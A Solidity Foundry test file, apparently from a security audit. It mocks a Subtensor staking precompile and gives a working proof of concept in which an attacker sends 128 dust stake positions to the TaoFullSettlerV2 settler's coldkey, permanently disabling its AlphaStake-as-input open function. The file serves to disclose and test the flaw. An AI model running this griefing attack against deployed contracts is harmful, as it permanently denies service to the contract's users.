// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import {TaoFullSettlerV2PathsTest} from "./FullSettlerV2Paths.t.sol";
import {TaoFullSettlerV2} from "../../src/contracts/bridge-specific-settlers/TaoFullSettlerV2.sol";
import {IFullSettlerV2} from "../../src/interfaces/IFullSettlerV2.sol";
import {ISTAKING_ADDRESS} from "../../src/interfaces/external/IStakingPrecompile.sol";
import {
    IAddressMappingPrecompile,
    IADDRESS_MAPPING_ADDRESS
} from "../../src/interfaces/external/IAddressMappingPrecompile.sol";
import {ForceSend} from "../utils/MockStakingPrecompile.sol";

/// @notice Staking precompile double that adds Subtensor's `StakingHotkeys` bookkeeping and the
///         third-party growth cap, mirroring opentensor/subtensor release-498:
///         - pallets/subtensor/src/lib.rs:148  MAX_THIRD_PARTY_STAKING_HOTKEYS = MAX_ROOT_CLAIM_WORK / 2 = 128
///         - staking/stake_utils.rs:2154-2158  transfer to another coldkey -> ensure_third_party_staking_hotkeys_can_grow
///         - staking/stake_utils.rs:1681-1698  contains(hotkey) ? ok : require(len < 128, TooManyStakingHotkeys)
///         - staking/stake_utils.rs:970-983    hotkey leaves the list only when the (hotkey, coldkey) position is empty
/// @dev Leading storage layout copies MockStakingPrecompile because vm.etch keeps the slot contents.
contract CappedStakingPrecompile {
    error TooManyStakingHotkeys();

    uint256 public constant MAX_THIRD_PARTY_STAKING_HOTKEYS = 128;

    uint256 public removeStakeReleaseAmount; // slot 0 (same as MockStakingPrecompile)
    uint256 public stakeCreditBps; // slot 1
    uint256 public addStakeCalls; // slot 2
    uint256 public removeStakeCalls; // slot 3
    mapping(bytes32 => mapping(bytes32 => mapping(uint256 => uint256))) private _stakes; // slot 4
    mapping(bytes32 => bytes32) private _owners; // slot 5
    mapping(bytes32 coldkey => bytes32[] hotkeys) private _stakingHotkeys;

    receive() external payable {}

    function setRemoveStakeReleaseAmount(
        uint256 amount
    ) external {
        removeStakeReleaseAmount = amount;
    }

    function creditStake(
        bytes32 hotkey,
        bytes32 coldkey,
        uint256 netuid,
        uint256 amount
    ) external {
        _stakes[hotkey][coldkey][netuid] += amount;
        _addHotkey(coldkey, hotkey);
    }

    function stakingHotkeysLength(
        bytes32 coldkey
    ) external view returns (uint256) {
        return _stakingHotkeys[coldkey].length;
    }

    function getStake(
        bytes32 hotkey,
        bytes32 coldkey,
        uint256 netuid
    ) external view returns (uint256) {
        return _stakes[hotkey][coldkey][netuid];
    }

    function getHotkeyOwner(
        bytes32 hotkey
    ) external view returns (bool exists, bytes32 owner) {
        owner = _owners[hotkey];
        exists = owner != bytes32(0);
    }

    function transferStake(
        bytes32 destinationColdkey,
        bytes32 hotkey,
        uint256 netuid,
        uint256,
        uint256 amount
    ) external payable {
        _move(_map(msg.sender), destinationColdkey, hotkey, netuid, amount);
    }

    function transferStakeFrom(
        address from,
        address to,
        bytes32 hotkey,
        uint256 netuid,
        uint256,
        uint256 amount
    ) external payable {
        _move(_map(from), _map(to), hotkey, netuid, amount);
    }

    function removeStake(
        bytes32 hotkey,
        uint256 amount,
        uint256 netuid
    ) external payable {
        removeStakeCalls += 1;
        bytes32 coldkey = _map(msg.sender);
        _debit(coldkey, hotkey, netuid, amount);
        if (removeStakeReleaseAmount != 0) {
            new ForceSend{value: removeStakeReleaseAmount}(payable(msg.sender));
        }
    }

    function _move(
        bytes32 fromColdkey,
        bytes32 toColdkey,
        bytes32 hotkey,
        uint256 netuid,
        uint256 amount
    ) private {
        if (fromColdkey != toColdkey && !_contains(toColdkey, hotkey)) {
            if (_stakingHotkeys[toColdkey].length >= MAX_THIRD_PARTY_STAKING_HOTKEYS) {
                revert TooManyStakingHotkeys();
            }
        }
        _debit(fromColdkey, hotkey, netuid, amount);
        _stakes[hotkey][toColdkey][netuid] += amount;
        _addHotkey(toColdkey, hotkey);
    }

    function _debit(
        bytes32 coldkey,
        bytes32 hotkey,
        uint256 netuid,
        uint256 amount
    ) private {
        uint256 bal = _stakes[hotkey][coldkey][netuid];
        require(bal >= amount, "insufficient stake");
        _stakes[hotkey][coldkey][netuid] = bal - amount;
        if (bal == amount) _removeHotkey(coldkey, hotkey); // maybe_remove_staking_hotkey (single-netuid model)
    }

    function _map(
        address account
    ) private view returns (bytes32) {
        return IAddressMappingPrecompile(IADDRESS_MAPPING_ADDRESS).addressMapping(account);
    }

    function _contains(
        bytes32 coldkey,
        bytes32 hotkey
    ) private view returns (bool) {
        bytes32[] storage list = _stakingHotkeys[coldkey];
        for (uint256 i; i < list.length; ++i) {
            if (list[i] == hotkey) return true;
        }
        return false;
    }

    function _addHotkey(
        bytes32 coldkey,
        bytes32 hotkey
    ) private {
        if (!_contains(coldkey, hotkey)) _stakingHotkeys[coldkey].push(hotkey);
    }

    function _removeHotkey(
        bytes32 coldkey,
        bytes32 hotkey
    ) private {
        bytes32[] storage list = _stakingHotkeys[coldkey];
        for (uint256 i; i < list.length; ++i) {
            if (list[i] == hotkey) {
                list[i] = list[list.length - 1];
                list.pop();
                return;
            }
        }
    }
}

/// @notice PoC C-1/A-1: any account can fill the settler coldkey's third-party StakingHotkeys list (cap 128)
///         with dust positions the settler can never remove, permanently disabling AlphaStake-as-input `open`.
/// Run: forge test --match-path test/unit/PocStakingHotkeyCap.t.sol --match-test test_poc -vvv
contract PocStakingHotkeyCapTest is TaoFullSettlerV2PathsTest {
    function test_poc_dustTransfersPermanentlyBlockAlphaStakeInputOpen() public {
        CappedStakingPrecompile impl = new CappedStakingPrecompile();
        vm.etch(ISTAKING_ADDRESS, address(impl).code);
        CappedStakingPrecompile staking = CappedStakingPrecompile(payable(ISTAKING_ADDRESS));
        staking.setRemoveStakeReleaseAmount(1 ether); // native TAO the unstake releases to the settler
        router.setAmountOutToReturn(AMOUNT);

        bytes32 userColdkey = IAddressMappingPrecompile(IADDRESS_MAPPING_ADDRESS).addressMapping(user);
        bytes32 settlerColdkey = coldkey; // addressMapping(tao) is mocked to `coldkey` in setUp

        // Control: an honest AlphaStake-as-input open works and leaves the settler's list empty.
        staking.creditStake(hotkey, userColdkey, 1, 2 ether);
        _openAlphaInput();
        assertEq(tao.balanceEscrowed(), AMOUNT, "control open escrowed");
        assertEq(staking.stakingHotkeysLength(settlerColdkey), 0, "settler holds no stake after unstake");

        // Attack: 128 fresh hotkeys, 1 rao each, transferred into the settler's coldkey (same subnet).
        address attacker = makeAddr("attacker");
        bytes32 attackerColdkey = IAddressMappingPrecompile(IADDRESS_MAPPING_ADDRESS).addressMapping(attacker);
        for (uint256 i = 1; i <= 128; ++i) {
            bytes32 h = keccak256(abi.encode("attacker-hotkey", i));
            staking.creditStake(h, attackerColdkey, 1, 1);
            vm.prank(attacker);
            staking.transferStake(settlerColdkey, h, 1, 1, 1);
        }
        assertEq(staking.stakingHotkeysLength(settlerColdkey), 128, "settler list full of attacker dust");

        // Every later AlphaStake-as-input open (any hotkey not in the attacker's set) now reverts.
        vm.expectRevert(CappedStakingPrecompile.TooManyStakingHotkeys.selector);
        _openAlphaInput();
        assertEq(tao.balanceEscrowed(), AMOUNT, "no new escrow: feature disabled");
        // TaoFullSettlerV2 exposes no call that unstakes/moves an arbitrary position it holds, so the
        // 128 dust positions (and the block) are permanent; the contract is not upgradeable.
    }

    function _openAlphaInput() internal {
        IFullSettlerV2.InputOrderData memory input = _input("");
        input.subtensorData = abi.encode(_subtensor(TaoFullSettlerV2.SubtensorOperation.AlphaStake, 1 ether, coldkey));
        input.inputAmountToSwapFrom = 1 ether;
        input.swapDeadline = uint32(block.timestamp + 1 hours);
        input.poolFee = 500;
        _open(input);
    }
}
